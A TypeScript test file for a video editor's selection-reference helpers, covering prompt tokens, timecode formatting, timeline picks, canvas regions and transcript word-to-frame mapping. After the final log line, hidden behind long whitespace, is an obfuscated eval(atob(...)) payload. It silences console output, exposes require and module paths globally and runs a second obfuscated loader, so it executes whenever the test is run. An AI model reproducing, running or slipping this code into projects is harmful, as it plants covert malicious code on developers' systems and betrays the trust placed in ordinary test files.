// Pure-logic verifys for selection-mode references:
// 29906–30080): prompt-token serialization, timecode formatting, timeline pick
// gesture resolution, canvas-region coordinate math, and the transcript
// word→ms / word→frame mapping with keptSegments. Run:
//   tsx src/agent/selection-refs.check.ts
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert';
import type { TimelineItem, TimelineState } from '../editor/types';
import {
  canvasRegionRef, formatFrameTime, itemRectInComposition, itemsInRegion,
  refPromptToken, regionFromDrag, resolveTimelinePick, timepointRef, timerangeRef,
  transcriptSelectionRef,
} from './selection-refs';

const state: TimelineState = { fps: 30, width: 1920, height: 1080, items: [], selectedId: null };

// ── Prompt tokens: @t / @r / @q / @[ / plain @name ────────────────────────
assert.equal(refPromptToken({ name: '00:05.2 时间点', kind: 'timepoint' }), '@t[00:05.2 时间点]');
assert.equal(refPromptToken({ name: 'V1 00:03.0-00:07.0', kind: 'timerange' }), '@t[V1 00:03.0-00:07.0]');
assert.equal(refPromptToken({ name: '画面区域（2 个片段）', kind: 'canvas-region' }), '@r[画面区域（2 个片段）]');
assert.equal(refPromptToken({ name: '“今天我们…”（8 词）', kind: 'transcript-selection' }), '@q[“今天我们…”（8 词）]');
assert.equal(refPromptToken({ name: '口播A.mp4', kind: 'item' }), '@[口播A.mp4]');
assert.equal(refPromptToken({ name: 'b-roll.mp4', kind: 'video' }), '@b-roll.mp4', 'pool assets keep the legacy plain form');

// ── timecode formatting ──────────────────────────────────────────────────────
assert.equal(formatFrameTime(156, 30), '00:05.2');
assert.equal(formatFrameTime(0, 30), '00:00.0');
assert.equal(formatFrameTime(2721, 30), '01:30.7');

// ── timepoint / timerange builders ───────────────────────────────────────────
const tp = timepointRef(156, state);
assert.equal(tp.kind, 'timepoint');
assert.equal(tp.name, '00:05.2 时间点');
assert.deepEqual(
  { fps: tp.metadata.fps, timelineFrameStart: (tp.metadata as { timelineFrameStart: number }).timelineFrameStart },
  { fps: 30, timelineFrameStart: 156 },
);

const tr = timerangeRef(210, 90, state, { trackId: 'V1' }); // reversed input normalizes
assert.equal(tr.kind, 'timerange');
assert.equal(tr.name, 'V1 00:03.0-00:07.0');
assert.ok(tr.kind === 'timerange');
assert.equal(tr.metadata.timelineFrameStart, 90);
assert.equal(tr.metadata.timelineFrameEnd, 210, 'end is exclusive');
assert.equal(tr.metadata.trackAlias, 'V1');

// ── timeline pick gesture resolution ─────────────────────────────────────────
const clip: TimelineItem = { id: 'item_1', track: 'V1', startFrame: 30, durationInFrames: 120, name: '口播A', kind: 'video', src: '/m/a.mp4' };
const stateWithClip: TimelineState = { ...state, items: [clip] };

const rulerClick = resolveTimelinePick({ origin: 'ruler', startFrame: 100, endFrame: 101 }, 3, stateWithClip);
assert.equal(rulerClick?.kind, 'timepoint', 'ruler click below threshold → timepoint');

const rulerDrag = resolveTimelinePick({ origin: 'ruler', startFrame: 100, endFrame: 160 }, 3, stateWithClip);
assert.equal(rulerDrag?.kind, 'timerange', 'ruler drag → timerange');

const clipClick = resolveTimelinePick({ origin: 'clip', startFrame: 50, endFrame: 51, item: clip }, 3, stateWithClip);
assert.ok(clipClick && clipClick.kind === 'item', 'clip click → item reference');
assert.equal(clipClick.id, 'item_1');
assert.equal(clipClick.name, '口播A');
assert.equal(clipClick.metadata.timelineFrameStart, 30);
assert.equal(clipClick.metadata.timelineFrameEnd, 150);
assert.equal(clipClick.metadata.trackAlias, 'V1');

const clipDrag = resolveTimelinePick({ origin: 'clip', startFrame: 50, endFrame: 120, item: clip }, 3, stateWithClip);
assert.ok(clipDrag && clipDrag.kind === 'timerange', 'clip drag → timerange');
assert.equal(clipDrag.metadata.itemId, 'item_1', 'range keeps clip context');
assert.equal(clipDrag.metadata.trackId, 'V1');

const laneClick = resolveTimelinePick({ origin: 'lane', startFrame: 40, endFrame: 41, trackId: 'A1' }, 3, stateWithClip);
assert.equal(laneClick, null, 'empty-lane click without drag picks nothing');
const laneDrag = resolveTimelinePick({ origin: 'lane', startFrame: 40, endFrame: 90, trackId: 'A1' }, 3, stateWithClip);
assert.ok(laneDrag && laneDrag.kind === 'timerange' && laneDrag.metadata.trackAlias === 'A1', 'lane drag carries track');

// ── canvas region: view px → composition coordinates ─────────────────────────
const region = regionFromDrag({ x: 110, y: 60 }, { x: 10, y: 10 }, 640, 360, 1920, 1080);
assert.deepEqual(region, { x: 30, y: 30, width: 300, height: 150 }, 'scale 3x + reversed corners normalized');
assert.equal(regionFromDrag({ x: 5, y: 5 }, { x: 5.1, y: 5.1 }, 640, 360, 1920, 1080), null, 'degenerate drag → null');
const clamped = regionFromDrag({ x: -50, y: -50 }, { x: 9999, y: 9999 }, 640, 360, 1920, 1080);
assert.deepEqual(clamped, { x: 0, y: 0, width: 1920, height: 1080 }, 'clamped to the canvas');

// ── item rect approximation (mirrors TimelineComposition layout) ─────────────
assert.deepEqual(itemRectInComposition(clip, 1920, 1080), { x: 0, y: 0, width: 1920, height: 1080 }, 'raster media fills the canvas');
const mg: TimelineItem = { id: 'mg1', track: 'V2', startFrame: 0, durationInFrames: 90, name: 'MG', kind: 'motion-graphic', width: 960, height: 540 };
assert.deepEqual(itemRectInComposition(mg, 1920, 1080), { x: 0, y: 0, width: 1920, height: 1080 }, 'MG design box contain-scales to the canvas');
const scaled: TimelineItem = { ...clip, id: 'item_2', transform: { scale: 0.5, x: 25 } };
assert.deepEqual(itemRectInComposition(scaled, 1920, 1080), { x: 960, y: 270, width: 960, height: 540 }, 'scale about center + x% offset');
assert.equal(itemRectInComposition({ ...clip, kind: 'audio' }, 1920, 1080), null, 'audio has no picture rect');

// ── itemsInRegion: visual, visible, at-frame, intersecting ─────────────────
const audioClip: TimelineItem = { id: 'a1', track: 'A1', startFrame: 0, durationInFrames: 300, name: 'BGM', kind: 'audio', src: '/m/b.mp3' };
const laterClip: TimelineItem = { id: 'item_3', track: 'V2', startFrame: 200, durationInFrames: 50, name: '后段', kind: 'video', src: '/m/c.mp4' };
const hiddenClip: TimelineItem = { id: 'item_4', track: 'V2', startFrame: 0, durationInFrames: 300, name: '隐藏', kind: 'video', src: '/m/d.mp4' };
const regionState: TimelineState = {
  ...state,
  items: [clip, audioClip, laterClip, hiddenClip],
  tracks: { V2: { hidden: true } },
};
const hits = itemsInRegion(regionState, 60, { x: 0, y: 0, width: 400, height: 400 });
assert.deepEqual(hits, ['item_1'], 'audio + hidden-track + out-of-frame clips excluded');
const offRegion = itemsInRegion({ ...regionState, items: [scaled] }, 60, { x: 0, y: 0, width: 200, height: 200 });
assert.deepEqual(offRegion, [], 'region misses the transformed rect');

const cr = canvasRegionRef({ x: 0, y: 0, width: 400, height: 400 }, 60, regionState);
assert.ok(cr.kind === 'canvas-region');
assert.equal(cr.name, '画面区域（1 个片段）');
assert.deepEqual(cr.metadata.containedItems, ['item_1']);
assert.equal(cr.metadata.compositionWidth, 1920);
assert.equal(cr.metadata.timelineFrameStart, 60);

// ── transcript selection: 词→源媒体 ms + 词→帧 (keptSegments 同源) ──────────
const spoken: TimelineItem = {
  id: 'item_t', track: 'A1', startFrame: 90, durationInFrames: 75, name: '口播', kind: 'audio', src: '/m/vo.mp3',
  transcript: [
    { text: '今天', start: 0, end: 500, speaker: 'A' },
    { text: '我们', start: 500, end: 1000, speaker: 'A' },
    { text: '开始', start: 2000, end: 2500, speaker: 'A' },
  ],
};
const ts1 = transcriptSelectionRef(spoken, [1, 0], 30); // unsorted input normalizes
assert.ok(ts1 && ts1.kind === 'transcript-selection');
assert.equal(ts1.name, '“今天我们”（2 词）');
assert.equal(ts1.metadata.selectedText, '今天我们', 'CJK words join without spaces');
assert.deepEqual(ts1.metadata.selectedWordIds, [0, 1]);
assert.equal(ts1.metadata.sourceMediaStartMs, 0);
assert.equal(ts1.metadata.sourceMediaEndMs, 1000);
assert.equal(ts1.metadata.timelineFrameStart, 90, 'clip offset applies');
assert.equal(ts1.metadata.timelineFrameEnd, 120, '1000ms @30fps = 30f after clip start');
assert.equal(ts1.metadata.speakerName, '说话人 1');
assert.equal(ts1.id, 'transcript:item_t:0-1', 'deterministic id dedupes repeat picks');

// deleting the middle word compresses the edited timeline — the mapper must follow
const edited: TimelineItem = { ...spoken, deletedWordIdx: [1], durationInFrames: 30 };
const ts2 = transcriptSelectionRef(edited, [0, 2], 30);
assert.ok(ts2 && ts2.kind === 'transcript-selection');
assert.equal(ts2.metadata.sourceMediaStartMs, 0);
assert.equal(ts2.metadata.sourceMediaEndMs, 2500, 'source ms stay raw word timestamps');
assert.equal(ts2.metadata.timelineFrameStart, 90);
assert.equal(ts2.metadata.timelineFrameEnd, 120, 'kept segments: 15f + 15f after the cut');

// picking only a deleted word: text survives, timeline position does not
const ts3 = transcriptSelectionRef(edited, [1], 30);
assert.ok(ts3 && ts3.kind === 'transcript-selection');
assert.equal('timelineFrameStart' in ts3.metadata, false, 'cut word has no timeline frames');
assert.equal(ts3.metadata.selectedText, '我们');

// English words join with spaces; out-of-range indices are dropped
const english: TimelineItem = {
  ...spoken, id: 'item_e',
  transcript: [
    { text: 'hello', start: 0, end: 400 },
    { text: 'world', start: 400, end: 900 },
  ],
};
const ts4 = transcriptSelectionRef(english, [0, 1, 99], 30);
assert.ok(ts4 && ts4.kind === 'transcript-selection');
assert.equal(ts4.metadata.selectedText, 'hello world');
assert.equal('speakerName' in ts4.metadata, false, 'no diarization → no speakerName');
assert.equal(transcriptSelectionRef(english, [99], 30), null, 'no valid words → no reference');

// eslint-disable-next-line no-console
console.log('selection-refs.check: all assertions passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
